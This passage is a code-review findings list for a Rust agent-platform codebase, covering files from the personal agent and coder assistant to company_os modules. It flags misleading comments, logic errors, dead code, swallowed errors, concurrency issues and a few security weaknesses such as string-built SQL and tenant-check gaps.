- [27](src/bin/kb_builder.rs:27) **misleading**: The output path is hardcoded relative to the cwd, and the binary ignores HSM_COMPANY_FILES_DIR, which scripts/kb-builder-via-srt.sh configures and allowlists.

### `src/bin/ouroboros_gate.rs`

- [60](src/bin/ouroboros_gate.rs:60) **misleading**: When no evidence is given, the gate invents a bundle with a fake session id and coverage 1.0, and feeds that coverage into the SLO report and should_approve. It fails validation only because tool_calls is empty.

### `src/bin/personal_agent.rs`

- [330](src/bin/personal_agent.rs:330) **misleading**: "LadybugDB: ✓ active" and "Honcho inference: ✓ enabled" are printed unconditionally, even though startup succeeds when only home/config.json exists. The same pattern appears in bootstrap lines 1093-1096, which print Council/DKS/JouleWork as on regardless of config.
- [389](src/bin/personal_agent.rs:389) **swallowed-error**: A bind failure of the REST API only logs a warning inside the detached task. Line 393 has already printed the API URL as live, and the process keeps running without its API.
- [415](src/bin/personal_agent.rs:415) **misleading**: start_automation_worker and start_ttsr_worker return Option<JoinHandle> (None when disabled by env), but the result is dropped and "started" is logged regardless. Worker panics also go unobserved, unlike hsm_console, which keeps the handles.
- [449](src/bin/personal_agent.rs:449) **concurrency**: sync_world spawns a detached task per turn to write the world snapshot, with no ordering. A slower earlier task can overwrite a newer world in the shared API state.
- [994](src/bin/personal_agent.rs:994) **misleading**: get_relevant_beliefs is exact lowercase word matching over belief text, not a vector search.
- [1002](src/bin/personal_agent.rs:1002) **misleading**: `memory add --category` is accepted by the CLI and silently discarded.
- [1656](src/bin/personal_agent.rs:1656) **logic-error**: If EnterAlternateScreen or Terminal::new fails after enable_raw_mode, the `?` returns without disabling raw mode. That undermines the restore-always discipline later in the function.
- [1827](src/bin/personal_agent.rs:1827) **logic-error**: The "toggle display mode" handler writes "compact" or "full" into `state.model`, which holds the LLM model name shown in the UI and used by /model. It clobbers the model display.
- [1874](src/bin/personal_agent.rs:1874) **magic-constant**: This is a hardcoded model catalog with stale prices and specs (e.g. gpt-4 $30/$60, kimi-k1.5 "2M tokens", the "QwEncoder" typo) and no connection to any provider. It is shown to users as current model information.
- [1942](src/bin/personal_agent.rs:1942) **logic-error**: The containment check is backwards: it asks whether the catalog name contains the current model, so an empty or short model name matches the first entry, and full Ollama paths never match. short_name is computed but not used for the lookup.
- [2149](src/bin/personal_agent.rs:2149) **misleading**: The main loop never checks for /exit, so the command only prints a hint. /exit is still advertised as "Exit the TUI" in SLASH_COMMANDS and /help.
- [2212](src/bin/personal_agent.rs:2212) **dead-code**: Without keyboard-enhancement flags, terminals send Ctrl+M as CR, which crossterm reports as KeyCode::Enter, so ChangeModel is effectively unreachable. The same applies in tui_codex_demo.rs:144.

### `src/bin/teamd.rs`

- [10](src/bin/teamd.rs:10) **misleading**: Neither teamd nor TenantRegistry reads HSM_ROODB_URL; tenant storage is file-only. The documented persistence option does not exist on this path.
- [108](src/bin/teamd.rs:108) **logic-error**: `--flush-interval 0` is not rejected; tokio::time::interval panics on a zero period inside the spawned task. The panic is invisible and usage is never flushed.
- [133](src/bin/teamd.rs:133) **swallowed-error**: A failure to persist the orchestrator after recording inferred outcomes is discarded silently, together with the `if let Ok` on get_orchestrator.

### `src/cass/context.rs`

- [177](src/cass/context.rs:177) **dead-code**: RelevanceScorer::goal_relevance and level_appropriateness have no callers anywhere in src/, crates/ or tests/; the type is only re-exported.

### `src/cass/mod.rs`

- [93](src/cass/mod.rs:93) **misleading**: graph_score is PageRank centrality over hash-similarity edges only. Success never influences it, because boost_skill only updates node fields that nothing reads.
- [113](src/cass/mod.rs:113) **misleading**: The `semantic_score` field is filled with the combined score (0.6 semantic + 0.3 context + 0.1 centrality), not the semantic similarity.
- [218](src/cass/mod.rs:218) **security**: CASS persistence builds INSERT statements by string formatting with a hand-rolled escape instead of bound parameters, even though RooDb offers exec_drop with params. Backslash doubling is wrong under NO_BACKSLASH_ESCAPES.

### `src/cass/semantic_graph.rs`

- [166](src/cass/semantic_graph.rs:166) **dead-code**: boost_skill updates SkillNode.success_rate and usage_count, which nothing ever reads (nodes is private and has no accessor). The "boost importance" has no observable effect.

### `src/clean.rs`

- [1](src/clean.rs:1) **dead-code**: Both functions in this module are identity wrappers (`to_string()`) and nothing calls them; the clean_response methods elsewhere are unrelated private fns.

### `src/coder_assistant/agent_loop.rs`

- [164](src/coder_assistant/agent_loop.rs:164) **logic-error**: The write content (and edit oldText/newText) is trimmed. Every written file loses its trailing newline and any leading whitespace.
- [409](src/coder_assistant/agent_loop.rs:409) **logic-error**: Tool outputs are appended as bare Tool-role messages with no tool name or call id, and `tool_results: None`. When several calls run in one turn, the model cannot tell which output belongs to which call.

### `src/coder_assistant/mod.rs`

- [7](src/coder_assistant/mod.rs:7) **misleading**: No handoff implementation exists in coder_assistant, and AgentLoop hardcodes provider "ollama" with fixed max_tokens and temperature.
- [54](src/coder_assistant/mod.rs:54) **magic-constant**: The default is an "uncensored" community GGUF, and the same string is copy-pasted as a default in about 11 files. It also disagrees with AgentConfig's default (Qwen2.5-Coder-7B) for the same coder assistant.

### `src/coder_assistant/plugin_lifecycle.rs`

- [206](src/coder_assistant/plugin_lifecycle.rs:206) **security**: Any set value outside the truthy list (e.g. "enforce", "2", "enabled") evaluates false and turns the MCP vulnerability scan off, so the gate fails open on a typo.
- [237](src/coder_assistant/plugin_lifecycle.rs:237) **swallowed-error**: Failures to write the security scan report (and to create its directory at line 231) are silently discarded, so the audit trail can be missing with no signal.

### `src/coder_assistant/renderer.rs`

- [1](src/coder_assistant/renderer.rs:1) **dead-code**: No code uses anything in this module (DifferentialRenderer and MarkdownRenderer are only re-exported; SynchronizedOutput, EditorComponent and ToolCallRenderer are never referenced). The "differential" flush re-renders the whole content every time, and last_render is written but never read.
- [271](src/coder_assistant/renderer.rs:271) **logic-error**: `}}` is an escaped literal brace, so every H1 renders with a stray "}", and the H1/H2/H3 arms emit no trailing newline, so the next line is glued onto the heading. Severity is low only because nothing calls MarkdownRenderer.
- [307](src/coder_assistant/renderer.rs:307) **logic-error**: Every `*` is removed before the `"* "` bullet check at line 315, so that branch is unreachable and multiplication or glob text is mangled. The heading arms again drop the newline.
- [390](src/coder_assistant/renderer.rs:390) **logic-error**: EditorComponent tracks the cursor in bytes but moves it by 1, so backspace or delete next to a multibyte character calls String::remove off a char boundary and panics.
- [449](src/coder_assistant/renderer.rs:449) **misleading**: The completions offer stale pi-era tool names; the agent loop's built-in tools are now "read", "write", "edit" and so on (normalize_builtin_tool_name).

### `src/coder_assistant/schemas.rs`

- [302](src/coder_assistant/schemas.rs:302) **misleading**: The read tool's executor (read_text_file_capped) rejects any non-UTF-8 file, so images are not supported despite the description.
- [531](src/coder_assistant/schemas.rs:531) **dead-code**: This has no callers anywhere. It would also emit function parameters without the `required` list, which lives on ToolSchema rather than ObjectSchema, and with a non-standard `enum_values` key instead of `enum`.

### `src/coder_assistant/session.rs`

- [249](src/coder_assistant/session.rs:249) **swallowed-error**: delete() discards failures removing the JSON and the dialogue sidecar yet returns true. A session whose file could not be removed silently reappears on the next load_all.
- [369](src/coder_assistant/session.rs:369) **swallowed-error**: load_all silently skips sessions that fail to parse, exceed the size cap or have mismatched ids, and still returns Ok. Corrupted sessions vanish from listings with no signal.
- [481](src/coder_assistant/session.rs:481) **dead-code**: ProjectContext (load_from_dir, build_index, to_prompt) has no users in src, crates or tests. Its exclude check at line 525 also fails to match directory paths without a trailing slash, so it would still recurse through target/ and .git/.
- [563](src/coder_assistant/session.rs:563) **logic-error**: This byte-slices a String at 100 after a byte-length check, which panics when byte 100 falls inside a multi-byte UTF-8 character (for example an em dash in a file header). ProjectContext currently has no callers, so the panic is latent.

### `src/coder_assistant/streaming.rs`

- [56](src/coder_assistant/streaming.rs:56) **logic-error**: The timestamps come from now(), which is in seconds, so duration_ms only reports whole seconds times 1000. The u64 subtraction also underflows (panicking in debug builds) if the clock steps backwards.
- [257](src/coder_assistant/streaming.rs:257) **dead-code**: enable_tool_calls is never read, and the ToolCallStart/Args/End events are never produced by StreamingHandler. StreamingHandler itself is only re-exported and unused in the repo.

### `src/coder_assistant/tools.rs`

- [341](src/coder_assistant/tools.rs:341) **dead-code**: The elapsed time is computed and discarded; the audit only records second-granularity started_at/completed_at.
- [388](src/coder_assistant/tools.rs:388) **misleading**: Every execution error (IO failure, non-zero exit, timeout) is recorded in the audit as 'blocked(policy)', even when blocked=false. This makes ordinary failures look like policy denials.
- [895](src/coder_assistant/tools.rs:895) **misleading**: WasmCapability::ReadWorkspace and WriteWorkspace are only passed to the guest as JSON labels. The module is instantiated with no imports, so the capabilities grant nothing and a WriteWorkspace plugin cannot write.
- [1110](src/coder_assistant/tools.rs:1110) **logic-error**: Audit ids combine the tool name with seconds-resolution time, so two calls to the same tool within one second produce duplicate audit ids.
- [1266](src/coder_assistant/tools.rs:1266) **misleading**: read_text_file_capped's SecurityViolation (symlink refusal) and ValidationError (oversize, non-UTF-8) are flattened into IoError, so audits record blocked=false for security refusals. The test at line 2261 asserts IoError only because of this flattening.
- [1352](src/coder_assistant/tools.rs:1352) **logic-error**: Edit silently replaces the first of multiple matches with no uniqueness check, so ambiguous oldText edits the wrong location. An empty oldText passes `contains` and prepends newText to the file.
- [1383](src/coder_assistant/tools.rs:1383) **logic-error**: A model-supplied `timeout` overrides the operator's timeout_ms with no cap, so the agent can run a command for arbitrarily long. Separately, a configured timeout_ms under 1000 truncates to a 0-second timeout.
- [1423](src/coder_assistant/tools.rs:1423) **magic-constant**: Bash output is truncated at a hardcoded 10000 chars, independent of exfiltration_policy.max_output_chars, so raising the policy limit has no effect on bash.
- [1464](src/coder_assistant/tools.rs:1464) **swallowed-error**: rg's exit status and stderr are ignored, so an invalid regex (exit 2) produces empty stdout and is reported to the model as "No matches found".

### `src/communication/gossip.rs`

- [39](src/communication/gossip.rs:39) **dead-code**: GossipConfig.default_ttl is never read; MessageEnvelope::new hardcodes `ttl: 10` (protocol.rs line 40), so configuring it has no effect.
- [222](src/communication/gossip.rs:222) **misleading**: hot_process_interval is documented as 'How often to process hot rumors' but is used as a maximum forward count. Likewise `fanout` ('peers per round') is used as the number of rumors processed per round.
- [247](src/communication/gossip.rs:247) **logic-error**: cold_rumors is never pruned: expired and removed rumors stay in the list forever and are cloned and iterated every tick. Memory and work grow without bound.

### `src/communication/mod.rs`

- [209](src/communication/mod.rs:209) **dead-code**: CommunicationConfig.enable_swarm is never read; the swarm is always constructed and used regardless of the flag.

### `src/communication/protocol.rs`

- [19](src/communication/protocol.rs:19) **stub-or-fake**: routing and delivery_guarantee are always Flood/BestEffort and never read, so the advertised strategies (Epidemic, Learned neural routing, ExactlyOnce) do nothing.

### `src/communication/swarm.rs`

- [77](src/communication/swarm.rs:77) **logic-error**: retrieve pops the entire queue and silently drops messages that do not match, and the first agent to retrieve consumes 'broadcast' swarm messages so no other agent sees them.
- [184](src/communication/swarm.rs:184) **misleading**: The 'alignment' force averages neighbor positions (a second centroid), not headings or velocities, so it is not alignment in the flocking sense.
- [301](src/communication/swarm.rs:301) **misleading**: The code is inverse-distance weighting over a 3x3x3 neighborhood, not bilinear interpolation.
- [342](src/communication/swarm.rs:342) **misleading**: No diffusion is implemented; _diffusion_rate is stored but never used.
- [395](src/communication/swarm.rs:395) **logic-error**: `as i64` truncates toward zero, so the cell at 0 spans -9.99 to 9.99 (twice the width of other cells) and negative coordinates map to the wrong cell. floor() is needed.

### `src/company_os/acp_refusal_recorder.rs`

- [75](src/company_os/acp_refusal_recorder.rs:75) **copy-paste**: The ledger payload writes refusal.reason into both "code" and "reason", so the two fields are always identical. Either one is redundant, or a distinct code was intended.

### `src/company_os/adapter_protocol.rs`

- [17](src/company_os/adapter_protocol.rs:17) **misleading**: The function returns "vendor_cli", "rlm_repl" and "coding_worker", none of which is an adapter_id in adapter_catalog(), and it accepts any "vendor_cli:<anything>" prefix. For example, openclaw resolves to "vendor_cli" here but to "vendor_cli:openclaw" in adapter_manifest, so this normalizes into a different namespace …

### `src/company_os/adaptive_retrieval.rs`

- [363](src/company_os/adaptive_retrieval.rs:363) **logic-error**: Only the first and last characters are compared, so a query like `"refund" or "chargeback"` counts as one fully quoted phrase. It is routed ExactFactual with dense retrieval disabled, and lexical_query_for trims only the outer quotes, producing the phrase `refund" or "chargeback`.
- [373](src/company_os/adaptive_retrieval.rs:373) **logic-error**: The alphabetic disjunct makes any token of 4 or more characters that mixes a digit and a letter ("10am", "covid19", "mp3s") count as an identifier. That forces a long natural-language question into ExactFactual with embeddings and reranking disabled.
- [504](src/company_os/adaptive_retrieval.rs:504) **misleading**: With an explicit Temporal override (or its "recency"/"time" aliases) and no filter, the signal is "explicit_override:temporal", so temporal_phrase_only is false and the plan reports no_temporal_intent_or_filter while primary_intent is Temporal. The enabled reason "temporal_intent_or_filter" also claims intent can enab…

### `src/company_os/admission_control.rs`

- [283](src/company_os/admission_control.rs:283) **logic-error**: A budget_monthly_cents of 0 becomes Some(0) and blocks the task as agent_monthly_budget_exhausted. flywheel_selector filters `budget_monthly_cents > 0`, so it treats 0 as not configured, and the read model can mark blocked a task that the selector recommends.
- [357](src/company_os/admission_control.rs:357) **logic-error**: The handler maps autonomy_disabled to state needs_setup (line 458), but next_action only handles capacity_policy_missing and bead_evidence_not_current for that state. An autonomy-disabled setup gap therefore gets the fallback "Inspect blockers" action instead of configure_policy.
- [1177](src/company_os/admission_control.rs:1177) **misleading**: held_task_ids is compiled only under #[cfg(test)]; the admission read model uses effective_override_rows. The comment describes a production role this function does not have.
- [1753](src/company_os/admission_control.rs:1753) **logic-error**: The test is named for excluding uncorrelated tasks before the limit, but it only searches the SQL text and positions of substrings and never runs the query. It checks the wording of the SQL, not its behaviour.
- [1814](src/company_os/admission_control.rs:1814) **logic-error**: The lease test says it covers "the projection's two queries", but it runs its own copies of the SQL instead of calling admission_lease_conflicts or a shared row function. The handler's queries can change or break without this test failing.

### `src/company_os/adoption_packets.rs`

- [460](src/company_os/adoption_packets.rs:460) **logic-error**: event_payload builds a literal object with only the schema, packet, packet_digest and governance keys, so "allow" can never be present. The assertion cannot fail and proves nothing about "no runtime authority".

### `src/company_os/agent_channel.rs`

- [186](src/company_os/agent_channel.rs:186) **misleading**: `created_at` defaults to `now()` (transaction start) while `deliver_at` is `COALESCE($16, clock_timestamp())` at insert time. For an immediate send the two are not equal, and they diverge further after lock waits or in a caller-owned transaction.
- [660](src/company_os/agent_channel.rs:660) **misleading**: The HTTP owner/admin path already exists in `post_member` (lines 2371-2379), and it duplicates this function's kind check, insert and receipt instead of calling it; that duplication is how the receipt payloads drifted.
- [766](src/company_os/agent_channel.rs:766) **dead-code**: The only callers are tests, yet the doc calls this the Console discovery projection. The Console GET uses `list_channels_for_principal`; this unfiltered variant would expose private direct and named channels if anyone wired it up.
- [823](src/company_os/agent_channel.rs:823) **logic-error**: The "references only, never inline bytes" rule blocks just two key names and bounds nothing by size. Inline payloads under any other key, or an arbitrarily long `ref` string, pass, so attachment_refs sidesteps MAX_BODY_CHARS.
- [833](src/company_os/agent_channel.rs:833) **logic-error**: The replay fingerprint does not include `deliver_at`. A retry under the same key with a different delivery time is reported as the same request and silently returns the original schedule instead of the documented refusal for a different request.
- [1249](src/company_os/agent_channel.rs:1249) **misleading**: Idempotency conflicts are resolved before this allocation (lines 1211-1233), so no idempotency rollback ever undoes it. The refusals that follow allocation are the pending-cap and signature checks.
- [1890](src/company_os/agent_channel.rs:1890) **dead-code**: This "compatibility wrapper for callers" has no production callers in src, crates or tests; only this module's own unit tests use it.
- [1940](src/company_os/agent_channel.rs:1940) **swallowed-error**: `heartbeat_tx` drops `receipt_needed`, so presence heartbeats from the model tool (through the pool `heartbeat`) never produce the first-appearance or return-after-expiry receipt that the doc on `heartbeat_tx_with_receipt` describes. Only the HTTP route emits it.
- [2428](src/company_os/agent_channel.rs:2428) **copy-paste**: The HTTP membership receipt leaves out `principal_kind`, which the library path records under the same `company_os.channel_membership.v1` schema (line 737). A human or service seat added over HTTP therefore has no kind in its governance evidence.
- [2595](src/company_os/agent_channel.rs:2595) **misleading**: The doc comment (and http_ops line 1192) says the ack route is "one transaction on one connection". In fact the actor is resolved in a separate earlier transaction, outside the authority lock and snapshot; post_message and post_cursor do the same.
- [2750](src/company_os/agent_channel.rs:2750) **slop**: This opens a whole extra transaction (and stamps token usage) only to throw the resolved actor away; the heartbeat is attributed to the revalidated admission actor instead. Sibling routes do the reverse and use `resolve_actor`'s result, so how the actor is derived is inconsistent across the file.
- [3637](src/company_os/agent_channel.rs:3637) **misleading**: The test asserts only `Err(Refused)`. It checks neither the receipt count nor next_seq, and the code actually allocates the sequence before the cap check and relies on rollback, so the name promises something the test does not verify.

### `src/company_os/agent_chat_completion.rs`

- [211](src/company_os/agent_chat_completion.rs:211) **logic-error**: Any error from `prepare` for one run aborts the whole tick. Discovery is `ORDER BY company_id,run_id LIMIT 16`, so a run that fails every time starves every run after it on every 30s sweep, instead of being skipped or refused.

### `src/company_os/agent_chat_skill_routing.rs`

- [243](src/company_os/agent_chat_skill_routing.rs:243) **logic-error**: Without the decision-calibration feature, open_decision_episode runs unconditionally from http_companies.rs:5227 and pushes an "unavailable" warning even when mode is Off or selection failed (no recommendation). record_terminal_outcome likewise reports outcome_status "feature_disabled" for turns that never had routing.
- [556](src/company_os/agent_chat_skill_routing.rs:556) **magic-constant**: The outcome horizon is set 1ms after opening, the minimum that passes the `horizon > opened_at` validation. This makes the Mature-before-horizon guard meaningless and contradicts the terminal_outcome comment that mature evidence may be added later "at the episode's declared horizon".
- [586](src/company_os/agent_chat_skill_routing.rs:586) **misleading**: In Recommend mode the skill is only advisory and never enters the prompt, yet the episode records an Automated Resolve that selects it. The terminal success/failure is then observed against that resolution, which mixes non-applied recommendations into calibration evidence.

### `src/company_os/agent_definitions.rs`

- [152](src/company_os/agent_definitions.rs:152) **logic-error**: A closing delimiter at end of file without a trailing newline ("...\n---") is rejected as "frontmatter is not closed", and so is empty frontmatter ("---\n---\n"), because the marker requires a leading newline and a trailing newline.

### `src/company_os/agent_file_leases.rs`

- [5](src/company_os/agent_file_leases.rs:5) **misleading**: release() never takes the per-path advisory lock, and renew() takes it only after its row lock. The claim at lines 23-24 that the next mutation on a path receipts expiry is also wrong: only acquire and acquire_rename call reap_expired.
- [34](src/company_os/agent_file_leases.rs:34) **misleading**: This is stale: acquire, acquire_rename, release and active_lease are called from workspace_files.rs, which is mounted in http_api.rs, and from workspace_hashline.rs, which vcs_broker invokes. The module is on a live surface.
- [297](src/company_os/agent_file_leases.rs:297) **logic-error**: Expiry is computed from the application clock, but every liveness check (reap_expired, renew, active_lease_tx) compares it against the database's transaction-start now(). App/DB clock skew therefore silently lengthens or shortens every lease.

### `src/company_os/agent_hooks.rs`

- [251](src/company_os/agent_hooks.rs:251) **dead-code**: input_summary is length-checked (2048 bytes) and then never recorded or used, and session_id is likewise validated in validate_common and then dropped. Callers are told these fields matter, but they have no effect on the admission receipt.
- [796](src/company_os/agent_hooks.rs:796) **slop**: This only round-trips a derived Serialize/Deserialize struct through serde_json, which cannot fail unless serde itself breaks. It does not exercise deny_unknown_fields or the admission-vs-receipt effect comparison it appears to guard.

### `src/company_os/agent_runs.rs`

- [1213](src/company_os/agent_runs.rs:1213) **security**: Task and agent existence are checked against the path company before admission.require_company(company_id) runs at line 1253. A principal from another company gets a distinguishable 'task_id not in company' 400 versus the 403, which is a cross-tenant existence oracle for UUIDs.
- [1929](src/company_os/agent_runs.rs:1929) **copy-paste**: This fallback is copied from the no-history branch but sits inside the history_present==true branch, so an empty drift-function result is reported as history_present:false / drift_kind 'history_missing' even though history was just confirmed to exist. It still fails closed, but it misdiagnoses the cause.
- [2141](src/company_os/agent_runs.rs:2141) **logic-error**: Resume completion cancels the source run and records resumed_into_run_id without checking that replacement_run_id exists, belongs to this company, or differs from run_id. The test uses a random Uuid::new_v4() for it, so a dangling or foreign run id is accepted as the successor.
- [2434](src/company_os/agent_runs.rs:2434) **swallowed-error**: If writing the terminal-run failure-ledger row fails, the error is dropped with no log or metric, so self-improvement telemetry silently loses failures. The run update has already committed, so failing the request is not needed, but the error should at least be logged.
- [3266](src/company_os/agent_runs.rs:3266) **misleading**: This test and agent_run_patch_supports_compare_and_set_status_updates (line 3287) include_str! the file and count substrings, so they check source text rather than behaviour. For example, the CAS test still passes if $7 is bound to the wrong value or the conflict branch is unreachable.

### `src/company_os/agent_runs/feedback_learning.rs`

- [15](src/company_os/agent_runs/feedback_learning.rs:15) **misleading**: Nothing is consumed or marked: the query re-reads the earliest blocker on every call. Its body is used only as a fallback when the run has no summary (line 57), so the derived failure is classified from the run's own summary rather than from the human blocker text.

### `src/company_os/agent_runtime.rs`

- [43](src/company_os/agent_runtime.rs:43) **misleading**: The reported ollama_host prefers OLLAMA_HOST, but the runtime's ollama_endpoint reads only OLLAMA_URL (default localhost:11434). When both are set differently, the health response shows a host the client never contacts.
- [136](src/company_os/agent_runtime.rs:136) **logic-error**: When HSM_LLM_PROVIDER_ORDER names only providers that are unavailable, the health snapshot reports an ollama-only chain labelled env_override. The real client in that case warns and falls back to the full default order (e.g. openrouter when its key is set), so the reported chain differs from what runs.
- [151](src/company_os/agent_runtime.rs:151) **misleading**: HSM_OPENROUTER_API_KEY is counted as making OpenRouter available (here and at line 182), but LlmClient::try_openrouter reads only OPENROUTER_API_KEY. With only the HSM_ key set, the dashboard advertises openrouter as primary while the runtime never uses it.

### `src/company_os/agent_transport_adapter.rs`

- [183](src/company_os/agent_transport_adapter.rs:183) **concurrency**: The object-store upload runs while a Postgres transaction holding pg_advisory_xact_lock is open, so a slow or hung upload keeps a pooled connection idle in transaction and blocks every other writer to the same locator.
- [651](src/company_os/agent_transport_adapter.rs:651) **dead-code**: Nothing in src/, crates/ or tests/ references this constant; the landing event actually uses `detached_work::durable::LANDING_EVENT`, a duplicate that can drift.
- [783](src/company_os/agent_transport_adapter.rs:783) **misleading**: Production constructs the service with `with_company_gateway` (http_companies.rs:5402); `with_journal` is called only from tests, yet it is public and not cfg(test).
- [985](src/company_os/agent_transport_adapter.rs:985) **swallowed-error**: Five post-200 error paths (985, 996, 1013, 1028, 1035) discard capacity-lease release failures, while the connect-error path (957-964) and the non-2xx path (1129) report them. A failed release leaks provider capacity without a trace.
- [1092](src/company_os/agent_transport_adapter.rs:1092) **logic-error**: A success is recorded before persist_accepted_response/persist_finish. If either fails, call() at line 1301 records the same request again as a failure, so one request counts as both success and error on /metrics.
- [1824](src/company_os/agent_transport_adapter.rs:1824) **logic-error**: The test asserts nothing when either variable is set in the environment, so it silently passes on developer machines and in any CI that exports a provider key.

### `src/company_os/agents.rs`

- [139](src/company_os/agents.rs:139) **misleading**: This is a stale line reference: line 135 is the function's return type, and the lock call lock_mutation_authority_tx is at line 139.
- [537](src/company_os/agents.rs:537) **magic-constant**: Detecting temperature-restricted models by bare substring misses newer reasoning families such as o4-mini and matches any model id that happens to contain 'o1' or 'o3'.
- [1295](src/company_os/agents.rs:1295) **logic-error**: PATCH accepts any non-empty status string, while create_agent restricts status to active|paused. A typo such as 'Paused' is persisted and then matches neither the exact `status='active'` checks nor the `<> 'terminated'` filter consistently.
- [1659](src/company_os/agents.rs:1659) **logic-error**: org_chart filters out terminated agents, so an active agent whose reports_to names a terminated manager is neither a root nor anyone's child and silently disappears from `tree` while still appearing in `agents`.
- [1866](src/company_os/agents.rs:1866) **misleading**: When checkout_ref is non-empty but matches no active roster agent, the function returns an empty profile without ever consulting owner_persona, so the documented fallback does not exist.

### `src/company_os/asupersync_region.rs`

- [19](src/company_os/asupersync_region.rs:19) **misleading**: The emitted link-probe evidence names asupersync 0.3.4, but Cargo.toml pins `asupersync = "0.3.9"`, so the reported provenance is stale.

### `src/company_os/attended_session.rs`

- [337](src/company_os/attended_session.rs:337) **concurrency**: write_input performs a blocking write_all on the pty master. If the child stops reading stdin and the pty input queue fills, the call blocks indefinitely, and it would stall a Tokio worker if invoked from an async handler.
- [427](src/company_os/attended_session.rs:427) **dead-code**: spawn_attended, AttendedSpec, AttendedSession::write_input/resize, provision_attended_clone and reviewable_diff have no callers anywhere in src/, crates/, tests/ or native/. The module's containment guarantees are exercised only through open_pty/attach_to_pty in its own tests.
- [471](src/company_os/attended_session.rs:471) **concurrency**: The output pump is a detached, never-joined OS thread that exits silently on any read error (`Err(_) => break`). Its duplicated master fd also keeps the pty alive after the AttendedSession is dropped, so the session has no completion seam and no error signal.
- [570](src/company_os/attended_session.rs:570) **logic-error**: The test named a_device_name_is_only_reserved_while_its_pty_lives only re-asserts the /dev/ prefix already covered by an_allocated_pty_names_a_real_device, so it cannot fail on the lease property it claims to pin.
- [594](src/company_os/attended_session.rs:594) **logic-error**: An OwnedFd can never hold a negative descriptor, so this assertion cannot fail. The doc comment says the master must be readable, but the test never reads it.
- [598](src/company_os/attended_session.rs:598) **misleading**: attach_to_pty deliberately does not use pre_exec (lines 237-242 explain that it hung the spawn), so this test proves nothing about pre_exec and the comment is stale.

### `src/company_os/background_jobs.rs`

- [13](src/company_os/background_jobs.rs:13) **misleading**: reconcile_orphans settles an expired job to `landed` or `failed` (not `lost`) when it finds an exact landing event already recorded. The module doc says every expired job becomes `lost`.
- [93](src/company_os/background_jobs.rs:93) **dead-code**: Only this file's own unit test calls this pub function. Nothing in src/ or crates/ calls it, so the reverse mapping has no production use.

### `src/company_os/bead_correlation.rs`

- [402](src/company_os/bead_correlation.rs:402) **misleading**: The doc for reconcile_pending_completions (stamps, logs, returns a count) was merged onto the pending_completion_stamps selector, which stamps nothing. The same mis-merge happens at lines 135-143 (link_bead_to_task doc on the _tx variant) and 188-196 (stamp_completion doc on stamp_completion_tx).
- [556](src/company_os/bead_correlation.rs:556) **misleading**: The first doc paragraph still says the sweep is global and that exposing it per-company is safe for that reason. The next paragraph, and the code, say the route now reconciles only the path company because the old global sweep was a cross-tenant bug, so the two paragraphs contradict each other.

### `src/company_os/bead_outbox.rs`

- [4](src/company_os/bead_outbox.rs:4) **misleading**: The module doc lists only `applied` and `reconciliation_required` as outcomes. The code, the status CHECK constraint, and the tests also settle operations as `refused`.
- [425](src/company_os/bead_outbox.rs:425) **misleading**: company_executor_begin_outbox also returns a NULL attempt without running any recheck or recording a breach receipt when a global, company, or policy exploration kill is already in force. In that case this error, and the "authority refusal receipt commit failed" text above it, describe a recheck and receipt that never…

### `src/company_os/blob_artifacts.rs`

- [135](src/company_os/blob_artifacts.rs:135) **swallowed-error**: When company_db is None the blob is still written to S3 and the handler returns ok:true with artifact_id null. The governed receipt and the index row are silently skipped, so the stored object cannot be found or audited.
- [153](src/company_os/blob_artifacts.rs:153) **slop**: This repeats the check already done at line 69 on the same immutable admission and body values, so it can never fail here.
- [332](src/company_os/blob_artifacts.rs:332) **misleading**: company_blob_artifacts has RLS disabled (the tenant-isolation inventory lists rls_enabled=false, and the ledger migration disables RLS on it). Isolation comes only from the explicit `company_id=$2` predicate, not from RLS.
- [392](src/company_os/blob_artifacts.rs:392) **concurrency**: The read-only tenant transaction, and its pooled connection, stays open during a network fetch of up to 16 MiB from object storage. Slow S3 reads can then hold down the read-only pool, the same starvation pattern hsm-20f removed elsewhere.

### `src/company_os/bundle.rs`

- [257](src/company_os/bundle.rs:257) **misleading**: schema_version is derived from which data happens to be present (1 when there are no agents, 5 when any task has caps), not from the format written, which always includes every field. ImportRequest never reads schema_version, so the number carries no format meaning.
- [426](src/company_os/bundle.rs:426) **slop**: Every loop iteration either inserts at least one goal or returns via the `!inserted` check, so there are at most len iterations. The `iterations > 3*len` guard can never fire; the agent loop at line 493 has the same dead guard.

### `src/company_os/business_data.rs`

- [210](src/company_os/business_data.rs:210) **security**: The `connector_id` from the caller is written into company_business_sources without checking that the connector belongs to `company_id`. The FK only references `company_connectors(id)`, so a source can point at another tenant's connector.
- [415](src/company_os/business_data.rs:415) **misleading**: The response labels `entity_counts` as 'ingested_counts', but that value is the caller-supplied counts merged with the counts actually ingested, so claimed-but-not-ingested numbers are reported as ingested.
- [520](src/company_os/business_data.rs:520) **misleading**: This doc paragraph belongs to compute_quality_checks but sits on gather_quality_checks, whose next paragraph says it 'persists nothing'. Line 679 has the same orphaned paragraph on gather_analytics_signals.
- [700](src/company_os/business_data.rs:700) **misleading**: `requires_live_data` is true exactly when live order data is present and false when it is missing, which inverts what the flag name says.
- [924](src/company_os/business_data.rs:924) **logic-error**: The customers listing projects `company_customers.external_id`, but since the source-records split nothing in src writes that column; ingest and intake write `external_ref`. Every newly ingested customer is therefore listed with a null external id.
- [1722](src/company_os/business_data.rs:1722) **misleading**: The doc says `upsert_quality_check` 'remains a pool wrapper so every existing caller is unchanged', but no such function exists anywhere in src. The same stale claim about `insert_analytics_signal` appears at line 1756.
- [1768](src/company_os/business_data.rs:1768) **misleading**: Every signal is stamped with a 30-day window, but none of the metrics behind it (all-time revenue, all-time ticket and inventory counts) is restricted to 30 days. The stored window misstates what the signal measured.
- [2273](src/company_os/business_data.rs:2273) **logic-error**: The test is named for (and documents) the source_id=NULL regression, but `record_sync_run` always upserts a source, so source_id is always Some. The replays resolve through the mirror row, the sourceless path is never exercised, and the test passes regardless of that fix.

### `src/company_os/canonical_promotion.rs`

- [149](src/company_os/canonical_promotion.rs:149) **misleading**: `FromStr` for DocKind declares an error type but never returns it: any typo'd kind silently becomes Decision. The `.unwrap_or(DocKind::Decision)` at the call site can therefore never fire.
- [274](src/company_os/canonical_promotion.rs:274) **misleading**: The filename embeds today's date, so re-promoting on a later day writes a new file instead of overwriting. Identical content also returns early without a commit, so the claimed 'new commit is created' does not happen.
- [417](src/company_os/canonical_promotion.rs:417) **dead-code**: This point is reached only after line 383 has proven the target file is staged, so the 'nothing to commit' tolerance (and the comment at line 391) is unreachable. It is also brittle, because it matches locale-dependent git stderr text.
